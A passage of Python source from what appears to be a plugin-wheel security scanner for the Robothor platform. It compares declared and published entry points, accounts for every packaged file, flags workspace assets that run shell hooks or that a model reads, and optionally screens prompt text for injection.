        # ROBOTHOR_PLUGIN_MANIFEST_MODE=enforce, which is NOT the shipped
        # default. So on a default instance nothing compared declared names to
        # actual surface at any stage.
        published = set(contents.entry_points.get(group, {}))
        expected = manifest.declares_entry_points(group)
        if expected is None:
            extra = len(published) - len(declared)
            if extra > 0:
                review.append(
                    f"The wheel publishes {len(published)} entry point(s) into {group} "
                    f"({', '.join(sorted(published))}) but {MANIFEST_NAME} declares "
                    f"{len(declared)} {kind}. An entry-point name is not a tool name, so "
                    "this cannot be matched exactly — declare `entry_points:` in the "
                    "manifest to make it exact."
                )
        else:
            names_declared = True
            undeclared = sorted(published - expected)
            if undeclared:
                blocked.append(
                    f"The wheel publishes the entry point(s) {', '.join(undeclared)} in "
                    f"{group}, which {MANIFEST_NAME}'s entry_points does not declare. "
                    "Undeclared surface is refused."
                )

    if groups and not names_declared:
        review.append(
            f"{MANIFEST_NAME} does not declare `entry_points:`, so what this wheel "
            "publishes is only compared at GROUP granularity. Name-level matching "
            "needs that field, or ROBOTHOR_PLUGIN_MANIFEST_MODE=enforce at load time."
        )

    ambient = sorted(set(groups) & _AMBIENT_GROUPS)
    if ambient:
        review.append(
            f"The wheel contributes to {', '.join(ambient)} — these run without a "
            "tool call, on a schedule or on every turn, so installing it changes "
            "what the engine does by itself."
        )
    return blocked, review


def scan_wheel(contents: WheelContents, *, scan_prompts: bool = False) -> ScanResult:
    """The verdict for one extracted wheel. Pure, offline, deterministic.

    **Every member is accounted for.** Code is parsed, prompt text is named,
    inert data is allowed by TYPE, and anything else is refused with the file
    named. The first version classified a walked file as either Python or
    prompt text and silently dropped the rest, which meant a wheel whose whole
    payload was a ``.pth``, a ``.so`` or a ``*.data/scripts/`` shell script came
    back ``safe`` with zero reasons -- a clean verdict about bytes nobody had
    opened.
    """
    blocked, review = _declaration_reasons(contents)

    root = contents.root
    sources: list[tuple[Path, str]] = []
    prompt_files: list[str] = []
    unscanned = 0
    members = 0

    try:
        walk = sorted(p for p in root.rglob("*") if p.is_file() and not p.is_symlink())
    except OSError as exc:
        return ScanResult(
            verdict=REVIEW,
            reasons=(f"The wheel could not be walked ({type(exc).__name__}).",),
            prompt_scan="static-only",
        )

    for path in walk:
        relative = path.relative_to(root).as_posix()
        members += 1
        kind, sentence = _classify_member(relative, contents.dist_info)
        if kind == "blocked":
            blocked.append(sentence)
        elif kind == "source":
            sources.append((path, relative))
        elif kind == "prompt":
            prompt_files.append(relative)

    # The execute bit is a header fact: extraction narrows every member to
    # 0600, so this is the only place it can still be seen.
    for member in contents.executable_members:
        blocked.append(
            f"{member} is an executable member: it ships with the execute bit set in "
            "the wheel's own headers. A plugin contributes through its entry points, "
            "never as a program somebody runs."
        )

    if len(contents.manifest_candidates) > 1:
        # Two declarations, and the installer pins one while the loader reads
        # the other. The drift check would catch the divergence at load time,
        # but "installed, verdict safe, never loads" is not an answer -- and the
        # property this whole pipeline sells ("the manifest the index signed is
        # the one the engine enforces") would not be established.
        blocked.append(
            "The wheel carries more than one genus-plugin.yaml ("
            + ", ".join(contents.manifest_candidates)
            + "), so which declaration the engine would enforce is ambiguous."
        )

    if len(sources) > MAX_SCAN_FILES:
        unscanned = len(sources) - MAX_SCAN_FILES
        sources = sources[:MAX_SCAN_FILES]

    for path, relative in sources:
        file_blocked, file_review = _scan_source(path, relative)
        blocked.extend(file_blocked)
        review.extend(file_review)

    if unscanned:
        review.append(
            f"{unscanned} Python file(s) were not scanned — the wheel holds more "
            f"than the {MAX_SCAN_FILES}-file limit, so the scan is incomplete."
        )

    prompt_scan = "static-only"
    if scan_prompts:
        # Screened over prompt text AND documentation: with the prompt rule
        # narrowed to files a model actually reads, a README is no longer an
        # automatic `review`, so the screen is the only thing that can raise
        # one over a document -- which is what makes the flag able to change a
        # verdict at all rather than only adding sentences under one.
        screened = sorted({*prompt_files, *(_text_members(root))})
        prompt_scan, prompt_reasons = _screen_prompts(root, screened)
        review.extend(prompt_reasons)
    if prompt_files:
        review.append(
            f"The wheel ships prompt text ({', '.join(prompt_files[:5])}"
            f"{', …' if len(prompt_files) > 5 else ''}). Text a model reads is an "
            f"instruction channel; prompt screening here is {prompt_scan}."
        )

    review.extend(_workspace_review(contents.manifest_text))
    remote_tools, remote_blocked = _remote_tools(contents.manifest_text)
    blocked.extend(remote_blocked)

    verdict = BLOCKED if blocked else (REVIEW if review else SAFE)
    return ScanResult(
        verdict=verdict,
        reasons=tuple(blocked + review),
        prompt_scan=prompt_scan,
        files_scanned=len(sources),
        prompt_files=tuple(prompt_files),
        members_accounted=members,
        remote_tools=remote_tools,
    )


def _remote_tools(manifest_text: str) -> tuple[dict[str, list[str]] | None, list[str]]:
    """The manifest's ``remote_tools``, as reported, and why it is blocked if it is.

    Read from the raw YAML: the parse keeps only well-formed names, and a
    malformed promise about who may run this wheel's tools from another tenant
    is a declaration nobody can review.
    """
    import yaml

    from robothor.plugins.manifest import (
        MANIFEST_NAME,
        REMOTE_TOOLS_ACCESS,
        REMOTE_TOOLS_KEY,
        parse_manifest,
    )

    try:
        data = yaml.safe_load(manifest_text or "") or {}
    except Exception:  # noqa: BLE001 - an unreadable manifest is judged elsewhere
        return None, []
    if not isinstance(data, dict) or REMOTE_TOOLS_KEY not in data:
        return None, []
    raw = data.get(REMOTE_TOOLS_KEY)
    where = f"{MANIFEST_NAME} {REMOTE_TOOLS_KEY}"
    if not isinstance(raw, dict):
        return None, [f"{where} must map read and write to lists of tool names."]
    unknown = sorted(str(key) for key in set(raw) - set(REMOTE_TOOLS_ACCESS))
    if unknown:
        return None, [f"{where} takes only read and write, not {', '.join(unknown)}."]
    report: dict[str, list[str]] = {}
    for access in REMOTE_TOOLS_ACCESS:
        names = raw.get(access, [])
        if not isinstance(names, list) or not all(isinstance(n, str) for n in names):
            return None, [f"{where}.{access} must be a list of tool names."]
        report[access] = sorted(set(names))
    reasons: list[str] = []
    both = sorted(set(report["read"]) & set(report["write"]))
    if both:
        reasons.append(f"{where} names {', '.join(both)} for both read and write.")
    manifest = parse_manifest(manifest_text)
    tools = (manifest.declares("handlers") | manifest.declares("schemas")) if manifest else set()
    foreign = sorted((set(report["read"]) | set(report["write"])) - tools)
    if foreign:
        reasons.append(
            f"{where} names {', '.join(foreign)}, which this manifest does not declare "
            "as its own tools."
        )
    return report, reasons


def _normalised(value: Any) -> str:
    """A declared path as ``assets.parse`` will read it (``./brain/x`` -> ``brain/x``).

    A path parse would refuse is returned as-is: the install refuses it anyway,
    and the reason should still name what was declared.
    """
    from robothor.templates.safety import TemplateSecurityError, safe_relative_path

    try:
        return safe_relative_path(str(value), label="declared path").as_posix()
    except TemplateSecurityError:
        return str(value)


def _workspace_review(manifest_text: str) -> list[str]:
    """``review`` reasons for every workspace asset the manifest declares.

    Before plugins could ship workspace files, a packaged ``.yaml`` was inert
    data and :func:`_classify_member` rightly waved it through. A declared
    asset is not inert: an agent manifest can register lifecycle hooks that run
    shell commands, ``docs/hooks/`` and workflows are executed by the engine,
    ``docs/webhooks.yaml`` and ``docs/webhooks.d/`` are loaded by it, a ``brain/`` file is text a model
    reads, and a patch changes an agent the plugin does not own. None of that is
    visible from member names, so it is read from the declaration -- normalised
    the way the installer normalises it, so ``./brain/x`` is ``brain/x``.
    """
    try:
        import yaml

        data = yaml.safe_load(manifest_text or "") or {}
    except Exception:  # noqa: BLE001 - an unreadable manifest is judged elsewhere
        return []
    if not isinstance(data, dict):
        return []

    def listed(key: str) -> list[Any]:
        value = data.get(key)
        return value if isinstance(value, list) else []

    reasons: list[str] = []
    agents = sorted(
        PurePosixPath(_normalised(a)).name for a in listed("agents") if isinstance(a, str)
    )
    if agents:
        reasons.append(
            f"The manifest ships agent(s) {', '.join(agents)}. A rendered agent manifest "
            "can declare lifecycle hooks, including `command` hooks the engine runs as "
            "shell; read the templates before accepting."
        )
    workflows = sorted(_normalised(w) for w in listed("workflows") if isinstance(w, str))
    if workflows:
        reasons.append(
            f"The manifest ships workflow(s) ({', '.join(workflows)}), which the engine runs."
        )
    patched = sorted(
        str(p.get("agent")) for p in listed("patches") if isinstance(p, dict) and p.get("agent")
    )
    if patched:
        reasons.append(
            f"The manifest patches agent(s) it does not own ({', '.join(patched)}), "
            "changing what they are told or allowed to do."
        )
    dests = sorted(
        _normalised(f.get("dest")) for f in listed("files") if isinstance(f, dict) and f.get("dest")
    )
    # A `skills:` entry is a directory installed under brain/skills/<its name>.
    skills = sorted(
        f"brain/skills/{PurePosixPath(_normalised(s)).name}"
        for s in listed("skills")
        if isinstance(s, str)
    )
    if skills:
        reasons.append(f"The manifest ships skills a model reads ({', '.join(skills)}).")
    by_kind = {
        "brain/": "writes brain/ files a model reads",
        "docs/hooks/": "writes docs/hooks/ files, which the engine executes (a `command` "
        "hook runs shell)",
        "docs/workflows/": "writes workflow files the engine runs",
        "docs/webhooks.yaml": "writes docs/webhooks.yaml, configuration the engine loads",
        "docs/webhooks.d/": "writes docs/webhooks.d/ channel drop-ins, configuration the "
        "engine loads",
    }
    for prefix, what in by_kind.items():
        hits = [d for d in dests if d == prefix or d.startswith(prefix)]
        if hits:
            reasons.append(f"The manifest {what} ({', '.join(hits)}).")
    other = [d for d in dests if not any(d == p or d.startswith(p) for p in by_kind)]
    if other:
        reasons.append(f"The manifest writes workspace files ({', '.join(other)}).")
    return reasons


def _text_members(root: Path) -> list[str]:
    """Documentation the prompt screen can read, when asked to."""
    found: list[str] = []
    for path in sorted(root.rglob("*")):
        if not path.is_file() or path.is_symlink():
            continue
        if path.suffix.lower() in (".md", ".markdown", ".rst", ".txt"):
            found.append(path.relative_to(root).as_posix())
    return found


def _screen_prompts(root: Path, relatives: list[str]) -> tuple[str, list[str]]:
    """Run the platform's existing injection screen over the wheel's prompt text.

    OPT-IN, and off by default, for two reasons that pull the same way. The
    screen belongs to the unattended-run path
    (:func:`robothor.engine.cron_safety.scan_assembled_cron_prompt`) and its
    pattern set is tuned for an assembled prompt rather than for documentation,
    so running it over every README would produce findings an operator learns to
    scroll past. And this module's contract is pure and offline: importing an
    engine module on the default path would make the verdict depend on what else
    is installed.

    So the default verdict for prompt text is ``static-only`` -- the honest
    statement that the bytes were noticed and not read. An import or a scan that
    fails here returns ``static-only`` with a sentence, never silence: "we could
    not check" reported as "clean" is the inert control this platform keeps
    shipping.
    """
    try:
        from robothor.engine.cron_safety import scan_assembled_cron_prompt
    except Exception as exc:  # noqa: BLE001 - no engine on the path is a normal state
        return "static-only", [
            "The prompt screen is not available on this instance "
            f"({type(exc).__name__}), so the shipped prompt text was not screened."
        ]

    findings: list[str] = []
    for relative in relatives[:MAX_SCAN_FILES]:
        try:
            text = (root / relative).read_text(encoding="utf-8", errors="replace")
            finding = scan_assembled_cron_prompt(text)
        except Exception as exc:  # noqa: BLE001
            return "static-only", [
                f"{relative}: the prompt screen could not run ({type(exc).__name__}), "
                "so this file was not screened."
            ]
        if finding:
            findings.append(f"{relative}: the prompt screen flagged this text ({finding}).")
    return ("flagged" if findings else "screened"), findings
